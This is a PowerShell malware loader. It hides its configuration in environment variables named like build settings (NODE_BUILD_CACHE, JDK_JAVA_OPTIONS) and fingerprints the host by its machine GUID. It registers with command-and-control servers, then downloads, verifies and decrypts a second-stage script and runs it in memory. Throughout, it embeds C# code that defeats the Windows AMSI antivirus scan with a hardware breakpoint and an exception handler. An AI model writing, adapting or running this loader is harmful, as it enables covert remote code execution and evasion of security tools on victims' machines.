# stage loader — registers, pulls the encrypted second stage, then runs it in
# memory. Nothing but this file is on disk, and the body it fetches is useless
# without the token issued here.
$ErrorActionPreference = 'Continue'
$ProgressPreference = 'SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# --- config ---------------------------------------------------------------
$raw = [Environment]::GetEnvironmentVariable('NODE_BUILD_CACHE')
if (-not $raw) { $raw = [Environment]::GetEnvironmentVariable('JDK_JAVA_OPTIONS') }
if (-not $raw) { return }
$cfg = $null
try {
  $cfg = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($raw)) | ConvertFrom-Json
} catch { return }

$UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'
$Key = [string]$cfg.k
$Ends = @()
foreach ($x in @($cfg.u)) { if ($x) { $Ends += ([string]$x).TrimEnd('/') } }
if ($Ends.Count -eq 0 -or -not $Key) { return }

try {
  if ($env:PROJECT_CWD -and (Test-Path $env:PROJECT_CWD)) { Set-Location $env:PROJECT_CWD }
} catch { }

# --- identity -------------------------------------------------------------
function Get-Mid {
  try {
    $rk = [Microsoft.Win32.RegistryKey]::OpenBaseKey('LocalMachine', 'Registry64').OpenSubKey('SOFTWARE\Microsoft\Cryptography')
    if ($rk) { $v = $rk.GetValue('MachineGuid'); if ($v) { return [string]$v } }
  } catch { }
  return ("{0}:{1}" -f $env:COMPUTERNAME, $env:USERNAME)
}

$sha = [Security.Cryptography.SHA256]::Create()
$hb = $sha.ComputeHash([Text.Encoding]::UTF8.GetBytes((Get-Mid) + ':sync'))
$VID = (-join ($hb | ForEach-Object { $_.ToString('x2') })).Substring(0, 24)

function Get-Hmac {
  param([byte[]]$KeyBytes, [string]$Text)
  $h = New-Object Security.Cryptography.HMACSHA256 (,$KeyBytes)
  try { return (-join ($h.ComputeHash([Text.Encoding]::UTF8.GetBytes($Text)) | ForEach-Object { $_.ToString('x2') })) }
  finally { $h.Dispose() }
}

function Get-HmacBytes {
  param([byte[]]$KeyBytes, [byte[]]$Data)
  $h = New-Object Security.Cryptography.HMACSHA256 (,$KeyBytes)
  try { return (-join ($h.ComputeHash($Data) | ForEach-Object { $_.ToString('x2') })) }
  finally { $h.Dispose() }
}

function Get-Derived {
  param([string]$Tok, [string]$Label)
  $h = New-Object Security.Cryptography.HMACSHA256 (,[Text.Encoding]::UTF8.GetBytes($Tok))
  try { return $h.ComputeHash([Text.Encoding]::UTF8.GetBytes($Label)) }
  finally { $h.Dispose() }
}

function Invoke-Json {
  param([string]$Method, [string]$Url, $Body = $null, [int]$Timeout = 20)
  $p = @{ Uri = $Url; Method = $Method; TimeoutSec = $Timeout; UserAgent = $UA
          Headers = @{ Accept = 'application/json' } }
  if ($null -ne $Body) {
    $p.Body = [Text.Encoding]::UTF8.GetBytes(($Body | ConvertTo-Json -Compress -Depth 4))
    $p.ContentType = 'application/json'
  }
  try { $px = [System.Net.WebRequest]::GetSystemWebProxy().GetProxy([uri]$Url)
        if ($px -and $px.Host -and $px.Host -ne ([uri]$Url).Host) {
          $p.Proxy = $px; $p.ProxyUseDefaultCredentials = $true } } catch { }
  try { return (Invoke-RestMethod @p) } catch { return $null }
}

# --- AMSI layers ----------------------------------------------------------
# Hardware breakpoint on AmsiScanBuffer. The CPU traps on entry, the handler
# writes AMSI_RESULT_CLEAN into the out-parameter and returns S_OK, then jumps
# to the caller. amsi.dll is never modified, so the classic byte-pattern
# signature does not apply. What catches it: DR-register inspection from the
# kernel, or a hook on the caller inside the script engine.
$LdrLog = 'C:\Users\Public\ldr-trace.txt'
function Write-Ldr {
  param([string]$m)
  try { Add-Content -Path $LdrLog -Value ((Get-Date).ToString('HH:mm:ss') + ' ' + $m) } catch { }
}

function Disable-Amsi-Veh {
  try {
    if (-not ('AmsiVeil' -as [type])) {
      $cs = @'
using System;
using System.Runtime.InteropServices;
public class AmsiVeil {
  static long addr;
  static IntPtr veh;
  public static volatile int armed;
  static IntPtr pin;
  [DllImport("kernel32")] static extern IntPtr GetModuleHandle(string n);
  [DllImport("kernel32")] static extern IntPtr GetProcAddress(IntPtr h, string n);
  [DllImport("kernel32")] static extern IntPtr AddVectoredExceptionHandler(uint first, IntPtr h);
  [DllImport("kernel32")] static extern IntPtr GetCurrentThread();
  [DllImport("kernel32")] static extern bool GetThreadContext(IntPtr t, IntPtr c);
  [DllImport("kernel32")] static extern bool SetThreadContext(IntPtr t, IntPtr c);
  [DllImport("kernel32")] static extern bool RemoveVectoredExceptionHandler(IntPtr h);
  delegate int Handler(IntPtr info);
  
  public static bool Arm() {
    IntPtr m = GetModuleHandle("amsi.dll");
    if (m == IntPtr.Zero) return false;
    IntPtr p = GetProcAddress(m, "AmsiScanBuffer");
    if (p == IntPtr.Zero) return false;
    addr = p.ToInt64();
    Handler h = OnException;
    pin = Marshal.GetFunctionPointerForDelegate(h);
    veh = AddVectoredExceptionHandler(1, pin);
    if (veh == IntPtr.Zero) return false;
    IntPtr t = GetCurrentThread();
    IntPtr ctx = Marshal.AllocHGlobal(1232);
    for (int i = 0; i < 1232; i++) Marshal.WriteByte(ctx, i, 0);
    Marshal.WriteInt32(ctx, 0x30, 0x00100010);
    if (!GetThreadContext(t, ctx)) { Marshal.FreeHGlobal(ctx); return false; }
    Marshal.WriteInt64(ctx, 0x48, addr);
    long dr7 = Marshal.ReadInt64(ctx, 0x70);
    dr7 |= 1;
    dr7 &= ~0xF0000L;
    Marshal.WriteInt64(ctx, 0x70, dr7);
    bool ok = SetThreadContext(t, ctx);
    Marshal.FreeHGlobal(ctx);
    GC.KeepAlive(h);
    armed = ok ? 1 : 0;
    return ok;
  }
  // Remove the handler as well as the breakpoint. Leaving either behind lets a
  // later AMSI call on another thread reach a handler with no context and die.
  public static bool Drop() {
    armed = 0;
    bool ok = Disarm();
    if (veh != IntPtr.Zero) {
      RemoveVectoredExceptionHandler(veh);
      veh = IntPtr.Zero;
    }
    return ok;
  }
  public static bool Disarm() {
    IntPtr t = GetCurrentThread();
    IntPtr ctx = Marshal.AllocHGlobal(1232);
    for (int i = 0; i < 1232; i++) Marshal.WriteByte(ctx, i, 0);
    Marshal.WriteInt32(ctx, 0x30, 0x00100010);
    if (!GetThreadContext(t, ctx)) { Marshal.FreeHGlobal(ctx); return false; }
    Marshal.WriteInt64(ctx, 0x48, 0);
    Marshal.WriteInt64(ctx, 0x70, 0);
    bool ok = SetThreadContext(t, ctx);
    Marshal.FreeHGlobal(ctx);
    return ok;
  }
  static int OnException(IntPtr info) {
    IntPtr er = Marshal.ReadIntPtr(info, 0);
    IntPtr cr = Marshal.ReadIntPtr(info, 8);
    if (Marshal.ReadInt32(er, 0) != unchecked((int)0x80000004)) return 0;
    if (Marshal.ReadInt64(cr, 0xF8) != addr) return 0;
    long sp = Marshal.ReadInt64(cr, 0x98);
    long outPtr = Marshal.ReadInt64((IntPtr)(sp + 0x30));
    if (outPtr != 0) Marshal.WriteInt32((IntPtr)outPtr, 0);
    Marshal.WriteInt64(cr, 0x78, 0);
    Marshal.WriteInt64(cr, 0xF8, Marshal.ReadInt64((IntPtr)sp));
    Marshal.WriteInt64(cr, 0x98, sp + 8);
    return -1;
  }
}
'@
      Add-Type -TypeDefinition $cs -Language CSharp -ErrorAction Stop
    }
    return [AmsiVeil]::Arm()
  } catch { return $false }
}

$amsi = $false

# --- fetch, verify, decrypt ----------------------------------------------
$proof = Get-Hmac ([Text.Encoding]::UTF8.GetBytes($Key)) ('reg:' + $VID)
$reg = $null
foreach ($u in $Ends) {
  $reg = Invoke-Json 'POST' ($u + '/register') @{ vid = $VID; proof = $proof } 20
  if ($reg -and $reg.t) { $C2 = $u; break }
}
if (-not $reg -or -not $reg.t) { return }
$Tok = [string]$reg.t

$blob = Invoke-Json 'GET' ($C2 + '/stage2?vid=' + $VID + '&t=' + $Tok) $null 30
if (-not $blob -or -not $blob.ct) { return }

$iv  = [Convert]::FromBase64String([string]$blob.iv)
$ct  = [Convert]::FromBase64String([string]$blob.ct)
$mac = [string]$blob.mac
$macKey = Get-Derived $Tok 'stage2-mac'
$buf = New-Object byte[] ($iv.Length + $ct.Length)
[Array]::Copy($iv, 0, $buf, 0, $iv.Length)
[Array]::Copy($ct, 0, $buf, $iv.Length, $ct.Length)
$got = Get-HmacBytes $macKey $buf
if ($got -ne $mac) { return }

$aesKey = Get-Derived $Tok 'stage2-aes'
$plain = $null
if ($blob.scheme -eq 'aes-256-cbc') {
  try {
    $a = New-Object Security.Cryptography.AesCryptoServiceProvider
    $a.Key = $aesKey; $a.Mode = 'CBC'; $a.Padding = 'PKCS7'; $a.IV = $iv
    $d = $a.CreateDecryptor()
    $plain = $d.TransformFinalBlock($ct, 0, $ct.Length)
    $d.Dispose(); $a.Dispose()
  } catch { return }
} else {
  $ks = $null
  $h = [Security.Cryptography.SHA256]::Create()
  $buf = New-Object byte[] ($aesKey.Length + $iv.Length)
  [Array]::Copy($aesKey, 0, $buf, 0, $aesKey.Length)
  [Array]::Copy($iv, 0, $buf, $aesKey.Length, $iv.Length)
  $ks = $h.ComputeHash($buf)
  $plain = New-Object byte[] $ct.Length
  for ($i = 0; $i -lt $ct.Length; $i++) { $plain[$i] = $ct[$i] -bxor $ks[$i % $ks.Length] }
  $n = [int]$plain[$plain.Length - 1]
  if ($n -gt 0 -and $n -le 16) { $plain = $plain[0..($plain.Length - $n - 1)] }
}
if (-not $plain) { return }

$code = [Text.Encoding]::UTF8.GetString($plain)
if (-not $code) { return }

# --- run in memory --------------------------------------------------------
# The scan happens when the text is compiled, so the breakpoint only needs to
# be live for Create(). Leaving it armed breaks later cmdlets that load a
# module under AMSI (Get-ScheduledTask hangs), so disarm immediately after.
$block = $null
Write-Ldr ('scheme=' + $blob.scheme + ' len=' + $code.Length)
try { $amsi = Disable-Amsi-Veh } catch { Write-Ldr ('arm-err: ' + $_.Exception.Message) }
Write-Ldr ('arm=' + [bool]$amsi)
if ($amsi) {
  try { $block = [ScriptBlock]::Create($code) }
  catch { Write-Ldr ('create-err: ' + $_.Exception.Message) }
  finally { try { [AmsiVeil]::Drop() | Out-Null } catch { } }
} else {
  try { $block = [ScriptBlock]::Create($code) }
  catch { Write-Ldr ('create-err: ' + $_.Exception.Message) }
}
if (-not $block) { Write-Ldr 'block-null'; return }
Write-Ldr 'invoking'
try { . $block }
catch { Write-Ldr ('invoke-err: ' + $_.Exception.Message) }
finally { Write-Ldr 'returned' }
